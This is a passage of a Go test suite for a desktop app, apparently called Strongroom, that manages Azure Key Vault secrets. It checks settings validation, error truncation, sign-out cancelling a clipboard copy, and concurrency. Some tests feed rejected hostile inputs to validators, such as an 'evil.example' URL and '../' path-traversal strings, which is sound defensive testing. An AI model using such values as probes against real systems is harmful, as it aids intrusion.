					err := call.call(f, t.Context())
					if said := fmt.Sprint(err); (tt.err == "") != (err == nil) || err != nil && (said != tt.err || reason(err) != tt.as) {
						t.Errorf("got %v", err)
					}
					if took := time.Since(from).Truncate(time.Second); took != tt.took {
						t.Errorf("it took %v, want %v", took, tt.took)
					}
					if did := call.did(f); did != tt.did {
						t.Errorf("it has opened %q, want %q", did, tt.did)
					}
					if len(f.questions) != 0 || len(f.changes()) != 0 {
						t.Errorf("asked %+v, sent %q", f.questions, f.changes())
					}
					time.Sleep(time.Minute) // every read has ended then
				})
			})
		}
	}
}

// The window names what it wants Microsoft's advice on, and Go has the address.
func TestAdvice(t *testing.T) {
	f := signedIn(t)
	// A page of another topic, or one that is not Microsoft's, would be the
	// wrong advice at the moment when somebody is about to act on it.
	const learn = "https://learn.microsoft.com/azure/key-vault/general/"
	for _, page := range [][2]string{
		{"softDelete", learn + "soft-delete-overview"},
		{"purgeProtection", learn + "soft-delete-overview#purge-protection"},
		{"roles", learn + "rbac-access-policy"},
		{"network", learn + "network-security"},
	} {
		if err := f.OpenAdvice(page[0]); err != nil || f.opened[len(f.opened)-1] != page[1] {
			t.Errorf("%s: opened %q, %v", page[0], f.opened, err)
		}
	}
	if len(f.opened) != 4 {
		t.Fatalf("opened %q", f.opened)
	}
	for _, topic := range []string{"", "Roles", "https://evil.example/", "learn.microsoft.com", "../network"} {
		if err := f.OpenAdvice(topic); err == nil {
			t.Errorf("opened %q for %q", f.opened[len(f.opened)-1], topic)
		}
	}
	if len(f.opened) != 4 {
		t.Errorf("opened %q", f.opened)
	}
}

func TestSettings(t *testing.T) {
	f := start(t, "")
	if got := f.Settings(); got.Theme != "system" || got.ClipboardSeconds != 30 || got.Pins == nil || got.Version != "2.0.0" || got.Demo {
		t.Errorf("got %+v", got)
	}
	if err := errors.Join(f.SetTheme("dark"), f.SetClipboardSeconds(0), f.SetPinned("payments-prod", true)); err != nil {
		t.Fatal(err)
	}
	if got := f.Settings(); got.Theme != "dark" || got.ClipboardSeconds != 0 || !slices.Equal(got.Pins, []string{"payments-prod"}) {
		t.Errorf("got %+v", got)
	}
	if got := f.Settings().Columns; !slices.Equal(got, []string{"expires", "updated"}) {
		t.Errorf("starts with the columns %q", got)
	}
	for _, want := range [][]string{{"tags", "created"}, {}} {
		if err := f.SetColumns(want); err != nil || !slices.Equal(f.Settings().Columns, want) || f.Settings().Columns == nil {
			t.Errorf("set the columns %q: %v, %q", want, err, f.Settings().Columns)
		}
	}
	for what, err := range map[string]error{
		"column": f.SetColumns([]string{"expires", "value"}), "column twice": f.SetColumns([]string{"tags", "tags"}),
		"theme": f.SetTheme("purple"), "negative": f.SetClipboardSeconds(-1), "too long": f.SetClipboardSeconds(3601), "pin": f.SetPinned("evil.example/", true),
	} {
		if err == nil {
			t.Errorf("accepted a bad %s", what)
		}
	}
	if got := f.Settings(); got.Theme != "dark" || got.ClipboardSeconds != 0 || len(got.Pins) != 1 || len(got.Columns) != 0 {
		t.Errorf("a refused value was kept: %+v", got)
	}
	if !slices.Equal(f.themes, []string{"dark"}) {
		t.Errorf("the window was told of %q, want dark, once it was saved", f.themes)
	}
	// Whatever a hand-edited file holds, the user can get rid of it.
	f = start(t, `{"pins":["not a vault"]}`)
	if err := f.SetPinned("not a vault", false); err != nil || len(f.Settings().Pins) != 0 {
		t.Errorf("cannot unpin: %v, %v", err, f.Settings().Pins)
	}
}

// The window can send megabytes where a word is wanted, and Azure, or something
// in its place, can answer with as much. What Strongroom says of either goes to
// the window and into the log, so it has an end: the first 4000 bytes of it,
// in whole characters, and then the words that say that there was more.
func TestWhatStrongroomSaysOfAnErrorHasAnEnd(t *testing.T) {
	// The number and the words are written out here, so that the test holds
	// them and not only that they are used.
	const most, more = 4000, "… Strongroom has left the rest out."
	f := signedIn(t)
	long := strings.Repeat("é", 1<<20)
	second := func(_ any, err error) error { return err }
	for what, err := range map[string]error{
		"a theme":        f.SetTheme(long),
		"a column":       f.SetColumns([]string{long}),
		"a setting":      f.SetUpdates(long),
		"a topic":        f.OpenAdvice(long),
		"a subscription": f.SetFolded(long, true),
		"a vault":        second(f.Versions(t.Context(), long, azure.Secret, "a")),
		"a version":      second(f.Reveal(t.Context(), "payments-prod", "a", long)),
		"an answer":      f.fail(nil, errors.New("Azure said: "+long)),
	} {
		if err == nil {
			t.Errorf("%s of two megabytes was taken", what)
			continue
		}
		said := err.Error()
		kept, cut := strings.CutSuffix(said, more)
		switch {
		case !utf8.ValidString(said):
			t.Errorf("what is said of %s has half a character in it", what)
		case what == "a vault":
			// Its error quotes no more of a name than a vault's name can have.
			if cut || len(said) > 100 {
				t.Errorf("what is said of %s has %d bytes", what, len(said))
			}
		// The character of this test has two bytes, so the last one can be left out.
		case !cut || len(kept) != most && len(kept) != most-1:
			t.Errorf("what is said of %s has %d bytes and ends %q, want the first %d bytes and then %q", what, len(said), said[max(0, len(said)-60):], most, more)
		}
		if sent, _ := json.Marshal(err); len(sent) > 2*most {
			t.Errorf("the window gets %d bytes for %s", len(sent), what)
		}
	}
	// What is short stays as it is.
	if err := f.SetTheme("purple"); err == nil || err.Error() != `there is no theme "purple"` {
		t.Errorf("a short error was changed: %v", err)
	}
}

// The window says how wide the user has made its panes and the columns of the
// lists. Go keeps a whole number of pixels for a pane or a column that there
// is, and only one that it can be.
func TestWidths(t *testing.T) {
	f := start(t, `{"paneWidths":{"details":360},"columnWidths":{"tags":300}}`)
	type widths = map[string]int
	same := func(panes, columns widths) bool {
		got := f.Settings()
		return got.PaneWidths != nil && got.ColumnWidths != nil && maps.Equal(got.PaneWidths, panes) && maps.Equal(got.ColumnWidths, columns)
	}
	if !same(widths{"details": 360}, widths{"tags": 300}) {
		t.Errorf("starts with %+v", f.Settings())
	}
	// A column keeps its width while the list does not show it.
	if err := errors.Join(f.SetColumns([]string{"expires"}), f.SetColumnWidth("type", 200), f.SetColumns([]string{"type", "tags"})); err != nil {
		t.Fatal(err)
	}
	if err := errors.Join(f.SetPaneWidth("sidebar", 320), f.SetPaneWidth("details", 0), f.SetColumnWidth("tags", 0), f.SetColumnWidth("tags", 0)); err != nil {
		t.Fatal(err)
	}
	if !same(widths{"sidebar": 320}, widths{"type": 200}) || !strings.Contains(f.saved(t), `"sidebar": 320`) {
		t.Errorf("got %+v, saved %s", f.Settings(), f.saved(t))
	}
	for name, limits := range store.PaneLimits {
		if err := errors.Join(f.SetPaneWidth(name, limits[0]), f.SetPaneWidth(name, limits[1])); err != nil {
			t.Errorf("%s cannot be as narrow or as wide as it can be: %v", name, err)
		}
		for _, bad := range []int{limits[0] - 1, limits[1] + 1, -limits[0], 1, math.MaxInt, math.MinInt} {
			if err := f.SetPaneWidth(name, bad); err == nil || !strings.Contains(err.Error(), fmt.Sprintf("between %d and %d pixels", limits[0], limits[1])) {
				t.Errorf("%s of %d pixels: got %v", name, bad, err)
			}
		}
	}
	for name, limits := range store.ColumnLimits {
		if err := errors.Join(f.SetColumnWidth(name, limits[0]), f.SetColumnWidth(name, limits[1])); err != nil {
			t.Errorf("%s cannot be as narrow or as wide as it can be: %v", name, err)
		}
		for _, bad := range []int{limits[0] - 1, limits[1] + 1, -limits[0], 1, math.MaxInt, math.MinInt} {
			if err := f.SetColumnWidth(name, bad); err == nil || !strings.Contains(err.Error(), fmt.Sprintf("between %d and %d pixels", limits[0], limits[1])) {
				t.Errorf("%s of %d pixels: got %v", name, bad, err)
			}
		}
	}
	if len(store.PaneLimits) != 2 || len(store.ColumnLimits) != len(store.Columns) {
		t.Errorf("there are limits for %d panes and %d of %d columns", len(store.PaneLimits), len(store.ColumnLimits), len(store.Columns))
	}
	for _, bad := range []string{"", "tabs", "Sidebar", "sidebar ", "tags", "paneWidths", "../sidebar", strings.Repeat("a", 4096)} {
		for _, width := range []int{0, 300} {
			if err := f.SetPaneWidth(bad, width); err == nil || !strings.Contains(err.Error(), "there is no pane") {
				t.Errorf("took %.60q for a pane: %v", bad, err)
			}
		}
	}
	for _, bad := range []string{"", "name", "value", "Tags", "tags ", "sidebar", "columnWidths", strings.Repeat("a", 4096)} {
		for _, width := range []int{0, 300} {
			if err := f.SetColumnWidth(bad, width); err == nil || !strings.Contains(err.Error(), "there is no column") {
				t.Errorf("took %.60q for a column: %v", bad, err)
			}
		}
	}
	want := [2]widths{{"sidebar": 480, "details": 2000}, {"expires": 480, "updated": 480, "created": 480, "type": 480, "tags": 480}}
	if !same(want[0], want[1]) {
		t.Errorf("a refused value was kept: %+v, want %v", f.Settings(), want)
	}
}

// The window names a subscription to fold away, and nothing else. Go knows the
// tenant, and keeps only what could be the ID of a subscription.
func TestSetFolded(t *testing.T) {
	f := signedIn(t)
	const production, development = "00000000-0000-0000-0000-00000000000a", "00000000-0000-0000-0000-00000000000b"
	folded := func() map[string][]string { return f.Settings().Folded }
	same := func(want map[string][]string) bool {
		return folded() != nil && maps.EqualFunc(folded(), want, slices.Equal[[]string])
	}
	if !same(map[string][]string{}) {
		t.Errorf("starts with %v", folded())
	}
	if err := errors.Join(f.SetFolded(production, true), f.SetFolded(strings.ToUpper(development), true), f.SetFolded(production, true)); err != nil {
		t.Fatal(err)
	}
	want := map[string][]string{string(home): {development, production}}
	if !same(want) {
		t.Errorf("got %v, want %v", folded(), want)
	}
	// What is folded away in one tenant is open in the next one.
	if _, err := f.SwitchTenant(t.Context(), string(other)); err != nil {
		t.Fatal(err)
	}
	if err := errors.Join(f.SetFolded(production, true), f.SetFolded(development, false)); err != nil {
		t.Fatal(err)
	}
	want[string(other)] = []string{production}
	if !same(want) {
		t.Errorf("got %v, want %v", folded(), want)
	}

	for _, bad := range []string{
		"", "Production", production[1:], production + "0", production + "\n", " " + production, "{" + production + "}",
		strings.ReplaceAll(production, "-", ""), strings.ReplaceAll(production, "-", "/"), "g" + production[1:], "../" + production[3:],
		"/subscriptions/" + production, strings.Repeat(production, 2), strings.Repeat("a", 4096),
	} {
		for _, fold := range []bool{true, false} {
			if err := f.SetFolded(bad, fold); err == nil {
				t.Errorf("took %.60q for a subscription", bad)
			}
		}
	}
	f.SignOut(t.Context())
	if err := f.SetFolded(development, true); err == nil {
		t.Error("folded a subscription away for nobody")
	}
	if !same(want) {
		t.Errorf("a refused value was kept: %v, want %v", folded(), want)
	}
}

// A secret that arrives late must not land on the clipboard of somebody who has
// signed out.
func TestSigningOutEndsACopy(t *testing.T) {
	f := signedIn(t)
	// With Azure's list of vaults there, the next token is the one for the
	// secret, and the user signs out while the vault is asked for it.
	if _, err := f.Vaults(t.Context()); err != nil {
		t.Fatal(err)
	}
	f.login.during = func() { f.SignOut(t.Context()) }
	if _, err := f.Copy(t.Context(), "payments-prod", "api-key-01", "", ""); err == nil || err.Error() != "you have signed out since, or changed the tenant" {
		t.Errorf("got %v, want that the user has signed out since", err)
	}
	if asked := f.azure.Requests(); len(asked) == 0 || asked[len(asked)-1] != "GET payments-prod /secrets/api-key-01/" {
		t.Errorf("the vault was not asked for the secret: %q", asked)
	}
	if f.board.text != "" {
		t.Errorf("the clipboard holds %q", f.board.text)
	}

	// Without that list, the first token is the one for the list, which says
	// whether the window may reach the vault. The user signs out while the
	// copy waits for it, and the vault is not asked for the secret at all.
	// The session asks for that token, and not the copy, so the copy can end
	// before the sign-out has.
	f = signedIn(t)
	out := make(chan struct{})
	f.login.during = func() { f.SignOut(t.Context()); close(out) }
	_, err := f.Copy(t.Context(), "payments-prod", "api-key-01", "", "")
	<-out
	if err == nil || err.Error() != errOver.Error() {
		t.Errorf("while it waits for the list of vaults: got %v, want that the user has signed out since", err)
	}
	if asked := f.azure.Requests(); len(asked) != 0 {
		t.Errorf("Azure was asked for %q", asked)
	}
	if f.board.text != "" {
		t.Errorf("the clipboard holds %q", f.board.text)
	}
}

// Whatever goes wrong, the window gets a sorted error it can show and never
// the SDK's dump of a response.
func TestEveryErrorIsMadeForTheWindow(t *testing.T) {
	f := signedIn(t)
	if _, err := f.Copy(t.Context(), "payments-prod", "api-key-03", "", ""); err != nil {
		t.Fatal(err)
	}
	f.board.busy = true
	f.azure.Intercept = func(w http.ResponseWriter, r *http.Request) bool {
		w.WriteHeader(http.StatusForbidden)
		_, _ = w.Write([]byte("internal details"))
		return true
	}
	f.login.cli, f.login.signIn = errors.New("no"), errors.New("no")
	f.noTerminal = errors.New("no")
	f.pick = filepath.Join(f.folder, "missing.csv")
	v := reflect.ValueOf(f.Service)
	checked := 0
	for i := range v.NumMethod() {
		m, name := v.Method(i), v.Type().Method(i).Name
		if name == "SignOut" || m.Type().NumOut() == 0 || m.Type().Out(m.Type().NumOut()-1) != reflect.TypeFor[error]() {
			continue
		}
		var in []reflect.Value
		for j := range m.Type().NumIn() {
			switch arg := m.Type().In(j); {
			case arg == reflect.TypeFor[context.Context]():
				in = append(in, reflect.ValueOf(t.Context()))
			case arg == reflect.TypeFor[azure.Kind]():
				in = append(in, reflect.ValueOf(azure.Secret))
			case arg == reflect.TypeFor[Expiry]():
				in = append(in, reflect.ValueOf(ExpiresSoon))
			case arg == reflect.TypeFor[search.Options]():
				in = append(in, reflect.ValueOf(search.Options{Regex: true}))
			case arg.Kind() == reflect.String && j == 1 && m.Type().In(0) == reflect.TypeFor[context.Context]() && name != "SwitchTenant" && name != "AllowVault":
				in = append(in, reflect.ValueOf("payments-prod"))
			case arg.Kind() == reflect.String:
				in = append(in, reflect.ValueOf("("))
			case arg == reflect.TypeFor[[]string]():
				in = append(in, reflect.ValueOf([]string{"("}))
			case arg.Kind() == reflect.Int:
				in = append(in, reflect.ValueOf(-1))
			case arg.Kind() == reflect.Bool:
				in = append(in, reflect.ValueOf(true))
			default:
				in = append(in, reflect.Zero(arg))
			}
		}
		out := m.Call(in)
		err, _ := out[len(out)-1].Interface().(error)
		var sorted failure
		if !errors.As(err, &sorted) || sorted.Reason == "" || sorted.Message == "" || strings.Contains(err.Error(), "internal details") {
			t.Errorf("%s gave the window %T: %v", name, err, err)
		}
		if text, jsonErr := json.Marshal(err); jsonErr != nil || !strings.Contains(string(text), `"reason":"`) {
			t.Errorf("%s: the window cannot read %s, %v", name, text, jsonErr)
		}
		checked++
	}
	if checked < 15 {
		t.Errorf("only %d methods checked", checked)
	}
}

func TestManyCallsAtOnce(t *testing.T) {
	f := signedIn(t)
	var wg sync.WaitGroup
	for i := range 40 {
		wg.Go(func() {
			switch i % 8 {
			case 0:
				_, _ = f.Vaults(t.Context())
			case 1:
				_, _ = f.Items(t.Context(), "payments-prod", azure.Secret, "")
			case 2:
				_, _ = f.FindItems("payments-prod", "key", search.Options{})
			case 3:
				_, _ = f.Copy(t.Context(), "payments-prod", "api-key-01", "", "")
			case 4:
				_, _ = f.SwitchTenant(t.Context(), string(other))
			case 5:
				_ = f.FindVaults("prod")
			case 6:
				_ = f.SetPinned("payments-prod", i%16 == 6)
			case 7:
				_ = f.Settings()
			}
		})
	}
	wg.Wait()
}
